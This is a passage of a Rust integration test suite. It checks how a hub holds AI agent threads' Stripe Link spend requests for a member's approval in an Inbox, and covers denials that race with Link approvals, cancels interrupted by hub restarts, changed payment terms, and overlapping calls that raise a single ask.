    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
}

/// The hub's next order: `spend-request <call> <id>`.
async fn link_ordered(w: &mut World, call: &str, id: &str) -> IntegrationOrder {
    let order = tokio::time::timeout(QUICK, w.studio.until("the hub's order", order_of)).await.unwrap_or_else(|_| panic!("{call} {id}: never asked"));
    assert_eq!(argv_of(&order), words(&["spend-request", call, id, "--format", "json"]));
    order
}

/// A yes met by the hub's own look on a request called cancelled, the look that
/// weighs it again still out as the member says no: that look failing takes
/// nothing back of the yes, and the ask, its action and the Inbox say it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_outlasts_a_second_look_that_fails_as_the_no_lands() {
    let mut w = link_world("integrations-proxy-link-yes-second-look").await;
    let id = "lsrq_497";
    let (asked, first) = link_followed(&mut w, id).await;
    let (ask, action) = (asked["pill_ask_id"].clone(), asked["pill_outward_id"].clone());
    link_marked_cancelled(&mut w, &action).await;
    link_ran(&mut w, &first, &json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    let second = link_ordered(&mut w, "retrieve", id).await;
    link_deny(&mut w, &ask, id, &[Value::Null, Value::Null]).await;
    link_failed(&mut w, &second).await;
    link_through_unconfirmed(&mut w, &ask, id);
    let said = link_row(&mut w, "outward_action", &action);
    assert_eq!(said["summary"], format!("Stripe Link spend request {id} denied in Inbox, approved at Link and not confirmed as cancelled there"), "{said}");
}

/// Link's yes met by the no's own cancel, while the ask cannot be read to say
/// whether it is over: Link is asked once more, and that look failing takes
/// nothing back of the yes.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_the_no_found_is_kept_while_its_ask_cannot_be_read() {
    let mut w = link_world("integrations-proxy-link-yes-unread").await;
    let id = "lsrq_498";
    let ask = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    w.client.done("ask.answer", json!({ "ask": ask, "part": "spend", "value": { "kind": "no" }, "through": "the app" }));
    let cancel = link_ordered(&mut w, "cancel", id).await;
    let db = rusqlite::Connection::open(w.hub.data.join("record.db")).unwrap();
    db.busy_timeout(Duration::from_secs(5)).unwrap();
    let row = ask.as_str().unwrap();
    let kept: String = db.query_row("SELECT body FROM r_ask WHERE id = ?1", [row], |r| r.get(0)).unwrap();
    let put = |body: &str| assert_eq!(db.execute("UPDATE r_ask SET body = ?2 WHERE id = ?1", [row, body]).unwrap(), 1);
    let mut unread: Value = serde_json::from_str(&kept).unwrap();
    unread["parts"] = json!("not to be read");
    put(&unread.to_string());
    link_failed(&mut w, &cancel).await;
    let look = link_ordered(&mut w, "retrieve", id).await;
    link_ran(&mut w, &look, &json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    let again = link_ordered(&mut w, "retrieve", id).await;
    put(&kept);
    link_failed(&mut w, &again).await;
    link_through_unconfirmed(&mut w, &ask, id);
}

/// The hub killed with a no on its way to Link, and started again.
fn link_hub_killed(w: &mut World) {
    w.hub.kill();
    w.hub.start_again();
    w.client = w.hub.client();
}

/// The studio, which keeps the Link account, connects to the hub again.
async fn link_studio_back(w: &mut World) {
    w.studio = World::studio_dials(&w.hub.address(), &w.studio_id, &w.studio_key, &LINK_FEATURES).await;
}

/// A no the hub was killed on before it was carried out at Link is taken up as
/// the hub starts, once the machine that keeps the account is connected, and
/// what came of it is said as for any no: over, not known (one Link had approved
/// in the Inbox too, with what it approved; one that only waited on its ask
/// alone, with no way opened to Link), or still going. One the ask already says
/// the end of, or that it is not known, is left as it is.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_no_the_hub_stopped_on_is_carried_out_as_it_starts() {
    let mut w = link_world("integrations-proxy-link-no-restart").await;
    let approved = |id: &str| json!({ "id": id, "status": "approved", "amount": 3_000, "currency": "usd" });
    let over = |id: &str| json!({ "id": id, "status": "canceled" });
    let nothing = [Value::Null, Value::Null];
    let mut raised = HashMap::new();
    for id in ["lsrq_770", "lsrq_771", "lsrq_772", "lsrq_773", "lsrq_774", "lsrq_775"] {
        let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        link_left_alone(&mut w, "its watch ended at its first look").await;
        if id == "lsrq_773" {
            assert_eq!(link_call(&mut w, "retrieve", id, approved(id)).await["pill_hold"], "terms_changed");
        }
        raised.insert(id, (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone()));
    }
    // What came of these was said before the hub stopped.
    link_deny(&mut w, &raised["lsrq_770"].0, "lsrq_770", &[over("lsrq_770")]).await;
    link_denied(&mut w, &raised["lsrq_770"].0, &raised["lsrq_770"].1, None, "cancelled");
    link_deny(&mut w, &raised["lsrq_771"].0, "lsrq_771", &nothing).await;
    link_denied(&mut w, &raised["lsrq_771"].0, &raised["lsrq_771"].1, Some("cancel_unconfirmed"), "open");
    // These were on their way: one no in words.
    let left = ["lsrq_772", "lsrq_773", "lsrq_774", "lsrq_775"];
    for id in left {
        let value = if id == "lsrq_774" { json!({ "kind": "text", "text": "Use the other card" }) } else { json!({ "kind": "no" }) };
        w.client.done("ask.answer", json!({ "ask": raised[id].0, "part": "spend", "value": value, "through": "the app" }));
        link_ordered(&mut w, "cancel", id).await;
    }
    link_hub_killed(&mut w);

    // Its machine is not back yet: nothing is said of them.
    tokio::time::sleep(Duration::from_millis(1_500)).await;
    for id in left {
        let (_, said, told) = link_after_no(&mut w, &raised[id].0);
        assert!(said != "cancel_unconfirmed" && told.is_empty(), "{id}: {said} {told:?}");
    }
    link_studio_back(&mut w).await;
    // The last given goes first.
    for (id, printed) in left.into_iter().rev().zip([[Value::Null, approved("lsrq_775")], [Value::Null, over("lsrq_774")], nothing.clone(), nothing.clone()]) {
        for (said, call) in printed.iter().zip(["cancel", "retrieve"]) {
            assert_eq!(argv_of(&link_says(&mut w, said).await), words(&["spend-request", call, id, "--format", "json"]));
        }
    }
    // It only waited, as far as is known: never sent to Link, and no notice.
    let said = wait("not confirmed", QUICK, || Some(link_after_no(&mut w, &raised["lsrq_772"].0)).filter(|said| said.1 == "cancel_unconfirmed"));
    assert_eq!((said.0, said.2), (json!("pending_approval"), vec![]));
    link_through_unconfirmed(&mut w, &raised["lsrq_773"].0, "lsrq_773");
    wait("over", QUICK, || (link_row(&mut w, "outward_action", &raised["lsrq_774"].1)["status"] == "cancelled").then_some(()));
    assert_eq!(wait("over on its ask", QUICK, || Some(link_after_no(&mut w, &raised["lsrq_774"].0)).filter(|said| said.0 != "pending_approval")), (json!("denied"), Value::Null, vec![]));
    link_denied(&mut w, &raised["lsrq_775"].0, &raised["lsrq_775"].1, Some("not_cancelled"), "open");
    let texts: Vec<String> = w.client.get("rows", json!({ "kind": "notice" })).as_array().unwrap().iter().filter(|r| r["row"]["key"].as_str().is_some_and(|key| key.starts_with("spend-"))).map(|r| r["row"]["text"].as_str().unwrap().to_owned()).collect();
    assert_eq!(texts.len(), 2, "{texts:?}");
    for title in ["Cancellation not confirmed in Link", "Payment not cancelled in Link"] {
        let text = format!("{title}\n\n25.00 USD requested for Example Shop. You denied it, but Link approved 30.00 USD. Check the payment in Link.");
        assert!(texts.contains(&text), "{texts:?}");
    }
    link_left_alone(&mut w, "the others were said already").await;

    // Said by now of each: another start asks nothing.
    link_hub_killed(&mut w);
    link_studio_back(&mut w).await;
    link_left_alone(&mut w, "nothing is left to carry out").await;
}

/// The words of the notices kept of `ask`'s payment.
fn link_told(w: &mut World, ask: &Value) -> Vec<String> {
    let end = format!(":{}", ask.as_str().unwrap());
    let rows = w.client.get("rows", json!({ "kind": "notice" }));
    rows.as_array().unwrap().iter().map(|r| &r["row"]).filter(|n| n["key"].as_str().is_some_and(|key| key.ends_with(&end))).map(|n| n["text"].as_str().unwrap().to_owned()).collect()
}

/// Link's yes first found after the no, its cancel still out, is on the ask as the
/// hub is killed: with Link not to be reached after, the next start tells of it,
/// once, with what Link approved where that is another sum, and its page is opened
/// from the ask. One that only waited, as far as is known, is told of nowhere.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_found_after_the_no_outlasts_a_hub_killed_before_its_cancel_is_over() {
    let mut w = link_world("integrations-proxy-link-yes-restart").await;
    let waited = link_call(&mut w, "retrieve", "lsrq_781", link_pending("lsrq_781", &json!(2_500), "usd")).await["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let mut yes = Vec::new();
    for (id, amount) in [("lsrq_780", 3_000), ("lsrq_782", 2_500)] {
        let (asked, look) = link_followed(&mut w, id).await;
        yes.push((id, amount, asked["pill_ask_id"].clone(), look));
    }
    let asks: Vec<(&str, Value)> = std::iter::once(("lsrq_781", waited.clone())).chain(yes.iter().map(|(id, _, ask, _)| (*id, ask.clone()))).collect();
    for (id, ask) in &asks {
        w.client.done("ask.answer", json!({ "ask": ask, "part": "spend", "value": { "kind": "no" }, "through": "the app" }));
        link_ordered(&mut w, "cancel", id).await;
    }
    for (id, amount, ask, look) in &yes {
        link_ran(&mut w, look, &json!({ "id": id, "status": "approved", "amount": amount, "currency": "usd" })).await;
        let kept = wait("its ask keeps the yes", QUICK, || Some(link_after_no(&mut w, ask)).filter(|(status, _, _)| status != "pending_approval"));
        let as_kept = if *amount == 2_500 { (json!("approved"), Value::Null) } else { (json!("requires_action"), json!("create_new_spend_request")) };
        assert_eq!(kept, (as_kept.0, as_kept.1, vec![]), "{id}: told of nowhere while the no is on its way");
    }

    link_hub_killed(&mut w);
    link_studio_back(&mut w).await;
    for (id, _) in asks.iter().rev() {
        for call in ["cancel", "retrieve"] {
            assert_eq!(argv_of(&link_says(&mut w, &Value::Null).await), words(&["spend-request", call, id, "--format", "json"]));
        }
    }
    let said = wait("not confirmed", QUICK, || Some(link_after_no(&mut w, &waited)).filter(|said| said.1 == "cancel_unconfirmed"));
    assert_eq!((said.0, said.2), (json!("pending_approval"), vec![]), "it only waited");
    for again in [false, true] {
        if again {
            link_hub_killed(&mut w);
            link_studio_back(&mut w).await;
            link_left_alone(&mut w, "said of each by now").await;
        }
        for (id, amount, ask, _) in &yes {
            link_through_unconfirmed(&mut w, ask, id);
            let sum = if *amount == 2_500 { "a payment" } else { "30.00 USD" };
            assert_eq!(link_told(&mut w, ask), [format!("Cancellation not confirmed in Link\n\n25.00 USD requested for Example Shop. You denied it, but Link approved {sum}. Check the payment in Link.")], "{id}");
        }
    }
}

/// The same of a no that was said already not to be confirmed, which no start takes
/// up again: Link's yes, first found by a thread's call or printed by the member's
/// own `Cancel again`, is on the ask and in the Inbox before Link is asked anything
/// more. A hub killed then has said it, once, with what Link approved where that is
/// another sum, and a try after that hears nothing takes none of it back. One that
/// only waited, as far as is known, is told of nowhere.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_found_once_a_no_is_not_confirmed_outlasts_a_hub_killed_as_it_tries_again() {
    let mut w = link_world("integrations-proxy-link-yes-again-restart").await;
    let approved = |id: &str, amount: i64| json!({ "id": id, "status": "approved", "amount": amount, "currency": "usd" });
    let mut asks = HashMap::new();
    for id in ["lsrq_787", "lsrq_788", "lsrq_789", "lsrq_790"] {
        let ask = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await["pill_ask_id"].clone();
        link_left_alone(&mut w, "its watch ended at its first look").await;
        link_deny(&mut w, &ask, id, &[Value::Null, Value::Null]).await;
        let said = wait("not confirmed", QUICK, || Some(link_after_no(&mut w, &ask)).filter(|said| said.1 == "cancel_unconfirmed"));
        assert_eq!((said.0, said.2), (json!("pending_approval"), vec![]), "{id}: it only waited, as far as is known");
        asks.insert(id, ask);
    }
    let sums = [("lsrq_787", "30.00 USD"), ("lsrq_788", "a payment"), ("lsrq_789", "30.00 USD")];
    let told = |w: &mut World, id: &str, sum: &str| {
        link_through_unconfirmed(w, &asks[id], id);
        assert_eq!(link_told(w, &asks[id]), [format!("Cancellation not confirmed in Link\n\n25.00 USD requested for Example Shop. You denied it, but Link approved {sum}. Check the payment in Link.")], "{id}");
        let step = link_row(w, "ask", &asks[id])["parts"][0]["spec"]["next_action"].clone();
        assert_eq!(step["display_message"], if sum == "a payment" { Value::Null } else { json!(format!("Link approved {sum}.")) }, "{id}: {step}");
    };

    // Found by a thread's call, the cancel it has tried again still out.
    for (id, amount) in [("lsrq_787", 3_000), ("lsrq_788", 2_500)] {
        assert_eq!(link_call(&mut w, "retrieve", id, approved(id, amount)).await["pill_hold"], "denied_in_inbox");
        link_ordered(&mut w, "cancel", id).await;
    }
    // Printed by the cancel of the member's own `Cancel again`, the look after it still out.
    let checking = link_check(&w, asks["lsrq_789"].as_str().unwrap());
    let cancel = link_ordered(&mut w, "cancel", "lsrq_789").await;
    link_ran(&mut w, &cancel, &approved("lsrq_789", 3_000)).await;
    link_ordered(&mut w, "retrieve", "lsrq_789").await;
    // One whose cancel, tried again too, has said nothing.
    let waiting = link_check(&w, asks["lsrq_790"].as_str().unwrap());
    link_ordered(&mut w, "cancel", "lsrq_790").await;
    for (id, sum) in sums {
        told(&mut w, id, sum);
    }

    // Each check ends with the hub, before another is there for it to be sent to again.
    w.hub.kill();
    for check in [checking, waiting] {
        assert!(!matches!(check.await, Ok(Ok(_))), "the hub was gone before its answer");
    }
    w.hub.start_again();
    w.client = w.hub.client();
    link_studio_back(&mut w).await;
    link_left_alone(&mut w, "each says already that it is not confirmed").await;
    for (id, sum) in sums {
        told(&mut w, id, sum);
        assert_eq!(link_checked(&mut w, &asks[id], &[Value::Null, Value::Null]).await, ("requires_action".to_owned(), false));
        told(&mut w, id, sum);
    }
    let waited = &asks["lsrq_790"];
    assert_eq!(link_after_no(&mut w, waited), (json!("pending_approval"), json!("cancel_unconfirmed"), vec![]), "it only waited");

    // Said to be over at last, or not to be: what was told before goes.
    assert_eq!(link_checked(&mut w, &asks["lsrq_787"], &[json!({ "id": "lsrq_787", "status": "canceled" })]).await, ("canceled".to_owned(), true));
    assert!(link_after_no(&mut w, &asks["lsrq_787"]).2.iter().all(|(_, past, _)| *past), "over");
    assert_eq!(link_checked(&mut w, &asks["lsrq_789"], &[Value::Null, approved("lsrq_789", 3_000)]).await, ("requires_action".to_owned(), false));
    let said = link_after_no(&mut w, &asks["lsrq_789"]).2;
    assert_eq!(said.iter().map(|(key, past, _)| (key.as_str(), *past)).collect::<HashMap<_, _>>(), HashMap::from([("spend-cancel-unconfirmed", true), ("spend-not-cancelled", false)]));
}

/// What the no's own cancel printed that Link approved is told, though the look
/// after it fails.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn what_a_cancel_says_link_approved_is_told_though_the_look_after_it_fails() {
    let mut w = link_world("integrations-proxy-link-cancel-says").await;
    let id = "lsrq_785";
    let ask = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_deny(&mut w, &ask, id, &[json!({ "id": id, "status": "approved", "amount": 3_000, "currency": "usd" }), Value::Null]).await;
    link_through_unconfirmed(&mut w, &ask, id);
    assert_eq!(link_told(&mut w, &ask), ["Cancellation not confirmed in Link\n\n25.00 USD requested for Example Shop. You denied it, but Link approved 30.00 USD. Check the payment in Link."]);
    assert_eq!(link_row(&mut w, "ask", &ask)["parts"][0]["spec"]["next_action"]["display_message"], "Link approved 30.00 USD.");
}

/// A no a hub up to v1.0.3 had cancelled, which said so on its payment alone, is
/// tried again while its machine is there, and is as it was where Link says
/// nothing of it; what Link does say of it is told.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_no_an_older_hub_had_cancelled_is_changed_by_links_word_alone() {
    let mut w = link_world("integrations-proxy-link-older-hub").await;
    let id = "lsrq_786";
    let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    link_left_alone(&mut w, "its watch ended at its first look").await;
    w.client.done("ask.answer", json!({ "ask": ask, "part": "spend", "value": { "kind": "no" }, "through": "the app" }));
    link_ordered(&mut w, "cancel", id).await;
    w.hub.kill();
    let summary = format!("Stripe Link spend request {id} denied in Inbox and cancelled at Link");
    let put = "UPDATE r_outward_action SET status = 'cancelled', body = json_set(body, '$.status', 'cancelled', '$.summary', ?2) WHERE id = ?1";
    assert_eq!(rusqlite::Connection::open(w.hub.data.join("record.db")).unwrap().execute(put, [action.as_str().unwrap(), &summary]).unwrap(), 1);
    w.hub.start_again();
    w.client = w.hub.client();
    link_studio_back(&mut w).await;
    let calls = ["cancel", "retrieve"].map(|call| words(&["spend-request", call, id, "--format", "json"]));
    for call in &calls {
        assert_eq!(argv_of(&link_says(&mut w, &Value::Null).await), *call);
    }
    link_left_alone(&mut w, "tried once").await;
    assert_eq!(link_after_no(&mut w, &ask), (json!("pending_approval"), Value::Null, vec![]));
    let row = link_row(&mut w, "outward_action", &action);
    assert_eq!((row["status"].as_str(), row["summary"].as_str()), (Some("cancelled"), Some(summary.as_str())));

    link_hub_killed(&mut w);
    link_studio_back(&mut w).await;
    for (call, said) in calls.iter().zip([Value::Null, json!({ "id": id, "status": "approved", "amount": 3_000, "currency": "usd" })]) {
        assert_eq!(argv_of(&link_says(&mut w, &said).await), *call);
    }
    link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");
}

/// Link let a request through and has not settled it (`submitted`,
/// `settled`): for other terms than the ask's, or for terms that cannot be
/// read, it is held as an approval is, whoever finds it. The ask keeps its
/// amount, currency and payee, so the `succeeded` that comes after matches
/// nothing it was not asked. For what was asked, it waits for that.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_on_its_way_is_held_to_what_the_ask_says() {
    let mut w = link_world("integrations-proxy-link-submitted").await;
    let mut n = 0;
    for status in ["submitted", "settled"] {
        for (amount, currency, why) in [(json!(3_000), "usd", "terms_changed"), (json!(2_500), "eur", "terms_changed"), (json!("25.00"), "usd", "amount_unreadable"), (json!(2_500), "dollars", "currency_unreadable")] {
            // Printed whole to the thread, then short to it and whole to the
            // hub.
            for short in [false, true] {
                let id = format!("lsrq_9{n:02}");
                n += 1;
                let ask = link_call(&mut w, "retrieve", &id, link_pending(&id, &json!(2_500), "usd")).await["pill_ask_id"].clone();
                let through = json!({ "id": id, "status": status, "amount": amount, "currency": currency, "merchant_name": "Another Shop" });
                let ran = if short { link_call_looked_into(&mut w, "retrieve", &id, json!({ "id": id, "status": status }), through).await } else { link_call(&mut w, "retrieve", &id, through).await };
                assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_auto_resume"), &ran["pill_ask_id"]), (Some(why), None, &ask), "{status} {amount} {currency}: {ran}");
                link_held(&mut w, &ask, why);
                assert_eq!(link_row(&mut w, "ask", &ask)["parts"][0]["spec"]["vendor"], "Example Shop", "the payee it asked for");
                assert_eq!(link_row(&mut w, "outward_action", &ran["pill_outward_id"])["status"], "open");
                // Paid, for the terms the ask never said.
                let ran = link_call(&mut w, "retrieve", &id, json!({ "id": id, "status": "succeeded", "amount": 3_000, "currency": "usd" })).await;
                assert_eq!(ran["pill_hold"], "terms_changed", "{ran}");
                link_held(&mut w, &ask, "terms_changed");
                assert_eq!(link_row(&mut w, "outward_action", &ran["pill_outward_id"])["status"], "open");
            }
        }
        // For what was asked: no hold, and answered once it is paid.
        let id = format!("lsrq_9{n:02}");
        n += 1;
        let ask = link_call(&mut w, "retrieve", &id, link_pending(&id, &json!(2_500), "usd")).await["pill_ask_id"].clone();
        let ran = link_call(&mut w, "retrieve", &id, json!({ "id": id, "status": status, "amount": 2_500, "currency": "usd" })).await;
        assert!(ran.get("pill_hold").is_none(), "{ran}");
        assert_eq!(link_row(&mut w, "ask", &ask)["state"], "open");
        link_call(&mut w, "retrieve", &id, json!({ "id": id, "status": "succeeded", "amount": 2_500, "currency": "usd" })).await;
        assert_eq!(link_row(&mut w, "ask", &ask)["parts"][0]["answer"]["value"]["kind"], "yes");
    }

    // Found by the hub's own poll.
    let mut pending = link_pending("lsrq_990", &json!(2_500), "usd");
    pending["expires_at"] = json!(now_ms() + 600_000);
    let ran = link_call(&mut w, "retrieve", "lsrq_990", pending).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    w.studio_runs(&json!([{ "id": "lsrq_990", "status": "submitted", "amount": 3_000, "currency": "usd" }]).to_string()).await;
    wait("the ask says why", QUICK, || (link_row(&mut w, "ask", &ask)["parts"][0]["spec"]["next_action"]["kind"] == "terms_changed").then_some(()));
    link_left_alone(&mut w, "it waits on the member").await;
    link_held(&mut w, &ask, "terms_changed");
    assert_eq!(link_checked(&mut w, &ask, &[json!({ "id": "lsrq_990", "status": "succeeded", "amount": 3_000, "currency": "usd" })]).await, ("requires_action".to_owned(), false));
    link_held(&mut w, &ask, "terms_changed");
    assert_eq!(link_row(&mut w, "outward_action", &action)["status"], "open");
}

/// One request, two threads: the second's call is weighed against the ask the
/// first has open, and raises none of its own. A word of Link's from before
/// it was held, come late, neither asks again nor lifts the hold; an ask that
/// only waits is said to be there, and to wake the thread that asked alone.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn another_threads_link_call_never_splits_a_request_in_two_asks() {
    let mut w = link_world("integrations-proxy-link-threads").await;
    let ran = link_call(&mut w, "retrieve", "lsrq_420", link_pending("lsrq_420", &json!(2_500), "usd")).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    let other_terms = json!({ "id": "lsrq_420", "status": "approved", "amount": 3_000, "currency": "usd" });
    assert_eq!(link_call(&mut w, "retrieve", "lsrq_420", other_terms).await["pill_hold"], "terms_changed");

    let first = link_second_thread(&mut w).await;
    let whole = |status: &str, amount: i64| json!({ "id": "lsrq_420", "status": status, "amount": amount, "currency": "usd" });
    for late in [link_pending("lsrq_420", &json!(3_000), "usd"), link_pending("lsrq_420", &json!(2_500), "usd"), whole("approved", 3_000), whole("succeeded", 2_500)] {
        let ran = link_call(&mut w, "retrieve", "lsrq_420", late).await;
        assert_eq!((&ran["pill_ask_id"], ran["pill_hold"].as_str(), ran.get("pill_auto_resume"), &ran["pill_outward_id"]), (&ask, Some("terms_changed"), None, &action), "{ran}");
        link_held(&mut w, &ask, "terms_changed");
        assert_eq!(link_row(&mut w, "outward_action", &action)["status"], "open");
        assert_eq!(link_asks(&mut w, "lsrq_420"), 1, "asked once");
    }
    // Back at the terms asked, last: held still, and those are not said to be
    // the ones that changed.
    assert_eq!(link_row(&mut w, "ask", &ask)["parts"][0]["spec"]["next_action"]["display_message"], "Check the payment in Link before making a new request.");

    // One that only waits.
    let waits = link_pending("lsrq_421", &json!(2_500), "usd");
    let second = std::mem::replace(&mut w.thread, first);
    let ran = link_call(&mut w, "retrieve", "lsrq_421", waits.clone()).await;
    assert_eq!(ran["pill_auto_resume"], true, "{ran}");
    let ask = ran["pill_ask_id"].clone();
    w.thread = second;
    let ran = link_call(&mut w, "retrieve", "lsrq_421", waits).await;
    assert_eq!((&ran["pill_ask_id"], ran["pill_auto_resume"].as_bool(), ran.get("pill_hold")), (&ask, Some(false), None), "{ran}");
    assert_eq!(link_asks(&mut w, "lsrq_421"), 1, "asked once");
    link_call(&mut w, "retrieve", "lsrq_421", json!({ "id": "lsrq_421", "status": "approved", "amount": 2_500, "currency": "usd" })).await;
    assert_eq!(link_row(&mut w, "ask", &ask)["parts"][0]["answer"]["value"]["kind"], "yes");
}

/// A `spend-request retrieve <id>` on the world's thread, its result left for
/// [`link_results`].
async fn link_retrieve(w: &mut World, id: &str) -> String {
    w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "personal", "args": ["spend-request", "retrieve", id, "--format", "json"] })).await
}

/// What each of `calls` is told, in whichever order they end; `seen` keeps
/// the others' that came meanwhile.
async fn link_results(w: &mut World, seen: &mut HashMap<String, Value>, calls: &[&String]) -> Vec<Value> {
    if !calls.iter().all(|call| seen.contains_key(*call)) {
        let all = w.laptop.until("each call's result", |frame| {
            let HubFrame::ToolResult(result) = frame else { return None };
            assert_eq!(result.error, None, "{}", result.content);
            seen.insert(result.call.clone(), serde_json::from_str(&result.content).unwrap());
            calls.iter().all(|call| seen.contains_key(*call)).then_some(())
        });
        tokio::time::timeout(QUICK, all).await.expect("results in time");
    }
    calls.iter().map(|call| seen[*call].clone()).collect()
}

/// Every ask in the record that names `id`.
fn link_asks(w: &mut World, id: &str) -> usize {
    w.client.get("rows", json!({ "kind": "ask" })).as_array().unwrap().iter().filter(|ask| ask.to_string().contains(id)).count()
}

/// Calls for one request that overlap: while the first waits on the hub's own
/// look at Link, another thread's would ask and have Link's yes held. The
/// request is asked about once all the same, and the hold is on that ask;
/// another request's call waits on none of it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn link_calls_that_overlap_a_slow_look_raise_one_ask_and_keep_its_hold() {
    let mut w = link_world("integrations-proxy-link-overlap").await;
    let mut seen = HashMap::new();
    let pending = link_pending("lsrq_430", &json!(2_500), "usd");
    let mut short = pending.clone();
    short.as_object_mut().unwrap().remove("amount");
    let looking = link_retrieve(&mut w, "lsrq_430").await;
    w.studio_runs_for(&looking, &json!([short]).to_string()).await;
    let look = tokio::time::timeout(QUICK, w.studio.until("the hub's own look", order_of)).await.expect("the hub looks");
    assert_eq!(argv_of(&look), words(&["spend-request", "retrieve", "lsrq_430", "--format", "json"]));

    link_second_thread(&mut w).await;
    let asking = link_retrieve(&mut w, "lsrq_430").await;
    w.studio_runs_for(&asking, &json!([pending]).to_string()).await;
    // Time for it to ask, were it not to wait its turn.
    tokio::time::sleep(Duration::from_secs(1)).await;
    let approved = link_retrieve(&mut w, "lsrq_430").await;
    w.studio_runs_for(&approved, &json!([{ "id": "lsrq_430", "status": "approved", "amount": 3_000, "currency": "usd" }]).to_string()).await;
    let other = link_retrieve(&mut w, "lsrq_431").await;
    w.studio_runs_for(&other, &json!([link_pending("lsrq_431", &json!(2_500), "usd")]).to_string()).await;
    let others = link_results(&mut w, &mut seen, &[&other]).await;
    assert!(others[0]["pill_ask_id"].is_string(), "asked while the look is on its way: {others:?}");
    tokio::time::sleep(Duration::from_secs(1)).await;

    let ran = IntegrationRunOutput { exit_code: Some(0), stdout: json!([pending]).to_string(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 9, live_view_url: None };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: look.id.clone(), result: IntegrationResult::Ran(ran) })).await;
    let ran = link_results(&mut w, &mut seen, &[&looking, &asking, &approved]).await;
    assert_eq!(link_asks(&mut w, "lsrq_430"), 1, "asked once: {ran:?}");
    let ask = ran[0]["pill_ask_id"].clone();
    for told in &ran {
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (&ask, &ran[0]["pill_outward_id"]), "{told}");
    }
    assert_eq!((ran[0]["pill_auto_resume"].as_bool(), ran[1]["pill_auto_resume"].as_bool()), (Some(true), Some(false)), "it wakes the thread that asked: {ran:?}");
    assert_eq!((ran[2]["pill_hold"].as_str(), ran[2].get("pill_auto_resume")), (Some("terms_changed"), None), "{ran:?}");
    link_held(&mut w, &ask, "terms_changed");
    assert_eq!(link_row(&mut w, "outward_action", &ran[0]["pill_outward_id"])["status"], "open");
}

/// First calls for one request that end together, with nothing for the hub to
/// look at: one of them asks, and the rest are told of that ask. The record
/// takes no write until all have ended, so not one finds another's ask there
/// by coming late.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn link_calls_that_end_together_raise_one_ask() {
    let mut w = link_world("integrations-proxy-link-together").await;
    let first = w.thread.clone();
    link_second_thread(&mut w).await;
    let second = w.thread.clone();
    let (mut calls, mut orders) = (Vec::new(), Vec::new());
    for (n, id) in ["lsrq_441"].into_iter().chain(["lsrq_440"; 6]).enumerate() {
        w.thread = if n % 2 == 0 { first.clone() } else { second.clone() };
        calls.push(link_retrieve(&mut w, id).await);
        orders.push((id, tokio::time::timeout(QUICK, w.studio.until("the call's run", order_of)).await.expect("the studio is asked")));
    }
    let db = rusqlite::Connection::open(w.hub.data.join("record.db")).unwrap();
    db.execute_batch("BEGIN IMMEDIATE").unwrap();
    for (n, (id, order)) in orders.iter().enumerate() {
        let ran = IntegrationRunOutput { exit_code: Some(0), stdout: json!([link_pending(id, &json!(2_500), "usd")]).to_string(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 9, live_view_url: None };
        w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
        if n == 0 {
            // The other request's ask is what the record is stuck on.
            tokio::time::sleep(Duration::from_millis(500)).await;
        }
    }
    // Well within the 5 s the record waits for its file.
    tokio::time::sleep(Duration::from_secs(1)).await;
    db.execute_batch("COMMIT").unwrap();
    let ran = link_results(&mut w, &mut HashMap::new(), &calls.iter().collect::<Vec<_>>()).await;
    let (other, ran) = ran.split_first().unwrap();
    assert_eq!(link_asks(&mut w, "lsrq_440"), 1, "asked once: {ran:?}");
    for told in ran {
        assert!(told["pill_ask_id"].is_string() && told["pill_outward_id"].is_string(), "{told}");
        assert_eq!((&told["pill_ask_id"], &told["pill_outward_id"]), (&ran[0]["pill_ask_id"], &ran[0]["pill_outward_id"]), "{told}");
    }
    assert!(other["pill_ask_id"].is_string() && other["pill_ask_id"] != ran[0]["pill_ask_id"], "{other}");
}

/// Link's answer to a run of the hub's it was sent before.
async fn link_ran(w: &mut World, order: &IntegrationOrder, printed: &Value) {
